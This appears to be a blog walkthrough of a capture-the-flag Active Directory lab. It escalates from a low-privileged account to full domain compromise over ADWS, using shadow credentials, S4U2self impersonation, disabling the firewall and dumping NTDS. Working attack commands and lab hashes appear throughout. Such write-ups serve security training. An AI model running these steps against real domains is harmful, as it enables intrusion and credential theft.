+++
title = "Millennium - Walkthrough"
date = "2026-12-13"
author = "nvru"
description = "Walkthrough for the Millennium lab (Medium Active Directory) on HackSmarter."
tags = [
  "ctf",
  "walkthrough",
  "windows",
  "active-directory",
  "adws",
  "soaphound",
  "soapy",
  "shadow-credentials",
  "kerberos",
  "s4u2self",
  "ntds",
  "krbtgt",
  "medium"
]
draft = false
+++

## Overview

- **Platform:** HackSmarter
- **OS:** Windows Server 2022 (build `10.0.20348`)
- **Difficulty:** `Medium`
- **Attacker IP:** `10.200.140.228`
- **Target IP:** `10.1.174.65`
- **Hostname:** `DC01.MILLENNIUM.CORP`
- **Domain:** `MILLENNIUM.CORP`
- **Initial Credentials:** `tester:Pencil Testers`

Millennium Corp recently underwent a penetration test that exposed significant
risk through SMB and LDAP attack paths. In response, the organization deployed
host-based firewall restrictions and hardened the traditional network services
across the environment.

Believing those mitigations were sufficient, Millennium Corp commissioned a
follow-up internal black box assessment under an **assumed breach** scenario.
I was placed inside the corporate network with a single low-privileged domain
account. SMB and LDAP were now heavily restricted or monitored, which meant the
usual Active Directory enumeration and lateral movement playbook would not
work.

The objective was to:

- Enumerate the environment under constrained network conditions.
- Identify alternative attack surfaces beyond SMB and LDAP.
- Escalate privileges to full domain compromise and prove post-compromise.

This lab is a good reminder that blocking two protocols does not remove the
underlying permissions. It only changes the channel used to abuse them.

---

## Enumeration

### Port Scanning

I started with a full service scan.

```bash
rustscan -a 10.1.174.65 -b 500 -- -Pn -sC -sV -A -oN nmap/init
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
60178/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
60190/tcp open  msrpc         Microsoft Windows RPC
60213/tcp open  msrpc         Microsoft Windows RPC
60243/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows
```

The RDP certificate identified the host as `DC01.MILLENNIUM.CORP` in the
`MILLENNIUM` domain.

The important part was what was missing. There was no `445/tcp`, and no
standard `389/636` LDAP listener. Port `139` was open, but SMB enumeration over
it did not work. The one unusual service was `9389/tcp`, Active Directory Web
Services (ADWS).

| Port | Service | Note |
| ---- | ------- | ---- |
| 53 | DNS | Domain controller DNS |
| 88 | Kerberos | Authentication |
| 135 | MS-RPC | RPC endpoint mapper |
| 139 | NetBIOS | Open, but SMB enumeration failed |
| 389/636 | LDAP | Not exposed |
| 445 | SMB | Not exposed |
| 3389 | RDP | `DC01.MILLENNIUM.CORP` |
| 5985 | WinRM | Remote management |
| 9389 | ADWS | Active Directory Web Services |

That last port was the whole box. ADWS exposes directory operations over SOAP,
so it can replace LDAP for both reading and, in some cases, writing.

### Hosts Entry

I tried to generate a hosts entry with NetExec.

```bash
nxc smb 10.1.174.65 --generate-hosts-file /etc/hosts
```

NetExec could not identify the host, so I added the entry manually.

```text
10.1.174.65     DC01.MILLENNIUM.CORP MILLENNIUM.CORP MILLENNIUM
```

This was required for Kerberos. Service tickets are tied to hostnames and SPNs,
not just IP addresses, so name resolution had to be correct before any of the
Kerberos steps would work.

### Why the Standard Path Failed

The provided account was a normal domain user, and the credentials were valid.
The problem was reachability. With no SMB and no direct LDAP bind, tools such as
`nxc` and `bloodyAD` could not talk to the directory in the usual way. The brief
made it clear this was intentional: the environment was designed to force a
change in technique, not a change in credentials.

Rather than spending time on filtered ports, I moved to the service that was
still reachable.

### ADWS Enumeration

ADWS listens on `9389/tcp` and exposes directory data through SOAP. It is often
left enabled for tools such as the Active Directory Administrative Center and
PowerShell's `ActiveDirectory` module. Because it is not LDAP, it can remain
available even when `389` and `636` are blocked.

I used **Soaphound.py**, a Python BloodHound collector that speaks ADWS.

```bash
pipx install git+https://github.com/j4s0nmo0n/Soaphound.py
```

```bash
soaphound -d millennium.corp -u tester -p 'Pencil Testers' \
  -dc DC01.MILLENNIUM.CORP --output-dir misc/bloodhound -c Stealth
```

![Soaphound collection over ADWS](/images/hsm/millennium/01.png)

The collection completed successfully and produced BloodHound-compatible output
without ever touching LDAP.

### BloodHound Analysis

I imported the collected data into BloodHound and checked the outbound rights
for `tester`.

The graph showed a `GenericAll` edge from `Domain Users` to the user `sully`.
Since `tester` is a member of `Domain Users`, that permission applied to the
account.

![GenericAll over sully](/images/hsm/millennium/02.png)

`GenericAll` over a user is a strong position. It normally allows a password
reset, but a password reset is noisy and can break the legitimate user's
access. A cleaner option is to add credential material to the account instead.
That is the shadow credentials attack.

---

## Foothold as sully

### Attempting a Password Reset

My first instinct was to reset `sully`'s password with bloodyAD.

```bash
bloodyAD --host '10.1.174.65' -d 'MILLENNIUM.CORP' \
  -u 'tester' -p 'Pencil Testers' \
  set password 'sully' 'Password123!'
```

![bloodyAD over LDAP failed](/images/hsm/millennium/03.png)

The operation failed because bloodyAD relies on LDAP. With LDAP filtered, the
write never reached the directory. The permission was present; the transport was
not.

### Shadow Credentials over ADWS

Instead, I used **SOAPy**, which performs the same directory writes over ADWS.

The shadow credentials technique abuses the `msDS-KeyCredentialLink` attribute.
If an attacker can write a key credential to a user or computer object, that
key can be used for PKINIT authentication and a certificate can be issued for
the account. No password change is required, and the legitimate user keeps
working.

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

```bash
SOAPy MILLENNIUM.CORP/tester:'Pencil Testers'@DC01.MILLENNIUM.CORP \
  --shadow-creds add --shadow-target sully
```

![Shadow credentials added to sully](/images/hsm/millennium/04.png)

SOAPy returned a PFX certificate and its password. I used `certipy` to
authenticate with the certificate and recover a Kerberos credential cache and
`sully`'s NT hash.

```bash
certipy auth -pfx <sully>.pfx -password '<pfx-password>' \
  -dc-ip 10.1.174.65 -domain MILLENNIUM.CORP -username sully
```

![sully TGT and NT hash](/images/hsm/millennium/05.png)

From this point I could operate as `sully` over Kerberos.

```bash
export KRB5CCNAME=sully.ccache
```

To confirm the ticket worked over ADWS, I queried the domain users.

```bash
SOAPy MILLENNIUM.CORP/sully@DC01.MILLENNIUM.CORP -k --users
```

The query succeeded, which confirmed that Kerberos authentication over ADWS was
working and that I no longer needed the original password.

---

## Domain Compromise

### sully's Rights over DC01

Back in BloodHound, `sully` had `GenericWrite` over the domain controller's
computer object, `DC01.MILLENNIUM.CORP`.

![sully has GenericWrite over DC01](/images/hsm/millennium/06.png)

`GenericWrite` over a computer object is enough to perform the same shadow
credentials attack against the machine account. That is a direct path to the
domain controller's own credentials.

### Shadow Credentials on DC01$

I repeated the technique, this time targeting `DC01$` and authenticating the
SOAPy request with `sully`'s Kerberos ticket.

```bash
SOAPy MILLENNIUM.CORP/sully@DC01.MILLENNIUM.CORP -k \
  --shadow-creds add --shadow-target 'DC01$'
```

![Shadow credentials added to DC01$](/images/hsm/millennium/07.png)

This returned a new PFX and password for the machine account.

### Authenticating as DC01$

I authenticated with the certificate to recover the machine account's NT hash
and a TGT.

```bash
certipy auth -pfx 6ZUK2r74.pfx -password 'aAe8JAPGyxf4fHq2AU9B' \
  -dc-ip 10.1.174.65 -domain MILLENNIUM.CORP -username 'DC01$'
```

![DC01$ NT hash and TGT](/images/hsm/millennium/08.png)

A valid TGT for `DC01$` is not enough to log in to WinRM directly. The ticket is
scoped to the machine account's own service principal, while WinRM validates
incoming tickets against `HTTP/DC01.MILLENNIUM.CORP`. The SPN has to match.

### S4U2self and WinRM

Because `DC01$` is a domain controller account, it can request a service ticket
on behalf of another user to itself using S4U2self. I impersonated the domain
administrator `athena` and rewrote the service name to the SPN that WinRM
expects.

```bash
getST.py -k -no-pass -dc-ip 10.1.174.65 \
  -self -impersonate athena \
  -altservice 'HTTP/DC01.MILLENNIUM.CORP' \
  'MILLENNIUM.CORP/DC01$'
```

![S4U2self ticket for athena](/images/hsm/millennium/09.png)

I pointed Kerberos at the resulting ticket and connected over WinRM.

```bash
export KRB5CCNAME='athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache'
evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP
```

![WinRM shell as athena](/images/hsm/millennium/10.png)

That provided an administrative shell on the domain controller without a single
SMB or LDAP connection in the chain.

---

## Post-Compromise: NTDS

### The IFM Attempt

With administrative access, my first plan was to create an Install From Media
(IFM) snapshot of NTDS. That is a clean way to extract the directory database,
but the network was unstable and the transfer kept failing.

Since `athena` had the required permissions, I changed approach. The host
firewall was the only thing still blocking SMB from my attack host, so I
disabled the firewall profiles from the WinRM session.

```powershell
Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False
```

### Dumping NTDS

With SMB reachable again, NetExec could perform the NTDS dump using the
Kerberos cache.

```bash
nxc smb DC01.MILLENNIUM.CORP --use-kcache --ntds
```

![NTDS dump and krbtgt hash](/images/hsm/millennium/11.png)

The dump returned the `krbtgt` NT hash.

```text
5c72593d9552612093430f0b40d112bc
```

The `krbtgt` hash is the proof of full domain compromise. It can be used to
forge Kerberos tickets, including a golden ticket, which grants persistent
domain-wide access. The objective was complete.

> In a real engagement, the firewall profiles should be re-enabled and the
> shadow credential entries removed after the assessment. In this lab, the
> snapshot was taken and the environment was reset.

---

## Tools

### Enumeration

```bash
cargo install rustscan
pipx install netexec
pipx install bloodhound-ce
```

### ADWS Collection and Writes

```bash
pipx install git+https://github.com/j4s0nmo0n/Soaphound.py
pipx install git+https://github.com/logangoins/SOAPy
```

### Kerberos and Access

```bash
pipx install certipy-ad
pipx install impacket
pipx install evil-winrm-py
gem  install evil-winrm
```

`getST.py` is part of Impacket. The `evil-winrm` command shown above comes from
(Ruby `evil-winrm` gem).

### ACL Abuse

```bash
pipx install bloodyAD
```

---

## Credentials

```text
tester:Pencil Testers

sully:aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e

DC01$:Shadow Credentials certificate (PFX)

krbtgt:5c72593d9552612093430f0b40d112bc
```

## Flags

```text
krbtgt NT hash:5c72593d9552612093430f0b40d112bc
```

Full domain compromise was proven with the `krbtgt` NT hash.

---

## Summary

Millennium was a constrained-network Active Directory box. SMB and LDAP were
firewalled or unavailable, so the normal enumeration and ACL abuse tools failed
even though the credentials were valid.

The way in was ADWS on port `9389`. Soaphound collected BloodHound data over
ADWS, which revealed that `tester` effectively held `GenericAll` over `sully`
through Domain Users. bloodyAD could not use that right because it relies on
LDAP, so SOAPy performed a shadow credentials attack over ADWS instead. That
produced a PFX for `sully`, which certipy exchanged for a TGT and NT hash.

BloodHound then showed that `sully` had `GenericWrite` over the `DC01` computer
object. Repeating the shadow credentials attack against `DC01$` produced a
certificate for the machine account. Since a `DC01$` TGT alone does not satisfy
WinRM's SPN checks, I used S4U2self with `-altservice` to forge an
`HTTP/DC01.MILLENNIUM.CORP` ticket impersonating `athena`, which provided an
administrative WinRM shell.

From there I disabled the host firewall and dumped NTDS over SMB with NetExec,
recovering the `krbtgt` NT hash and completing the domain compromise.
